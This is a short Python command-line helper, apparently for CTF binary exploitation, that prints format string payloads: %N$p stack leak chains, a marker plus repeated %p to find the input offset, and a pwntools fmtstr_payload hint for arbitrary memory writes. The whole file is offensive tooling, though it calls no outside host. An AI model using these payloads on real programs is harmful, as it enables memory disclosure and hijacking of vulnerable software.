#!/usr/bin/env python3
"""Format String Auto — 自动化 format string leak 和 write.

Usage:
    python3 fmt_auto.py leak <offset> [count]    — 从 offset 开始泄露 count 个地址
    python3 fmt_auto.py write <addr> <value>     — 往 addr 写 value (生成 payload)
    python3 fmt_auto.py find-offset <marker>     — 自动寻找输入在栈上的偏移

Example:
    python3 fmt_auto.py leak 6 10
    python3 fmt_auto.py write 0x404020 0x401234
"""
import sys


def gen_leak_payload(offset, count=1):
    """生成泄露地址的 payload."""
    payloads = []
    for i in range(count):
        payloads.append(f"%{offset + i}$p")
    return ".".join(payloads)


def find_offset_payload(marker="AAAAAAAA"):
    """生成用于寻找偏移的 payload."""
    return marker + ".%p" * 30

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)

    cmd = sys.argv[1]
    if cmd == "leak":
        offset = int(sys.argv[2])
        count = int(sys.argv[3]) if len(sys.argv) > 3 else 10
        print(f"[*] Leak payload (offset {offset}, count {count}):")
        print(gen_leak_payload(offset, count))
    elif cmd == "write":
        addr = int(sys.argv[2], 16)
        value = int(sys.argv[3], 16)
        offset = int(sys.argv[4]) if len(sys.argv) > 4 else 6
        print(f"[*] Write {hex(value)} to {hex(addr)} (offset {offset})")
        print(f"[*] Use pwntools: fmtstr_payload({offset}, {{{hex(addr)}: {hex(value)}}})")
    elif cmd == "find-offset":
        marker = sys.argv[2] if len(sys.argv) > 2 else "AAAAAAAA"
        print(f"[*] Send this payload, find '{marker.encode().hex()}' in output:")
        print(find_offset_payload(marker))
    else:
        print(__doc__)
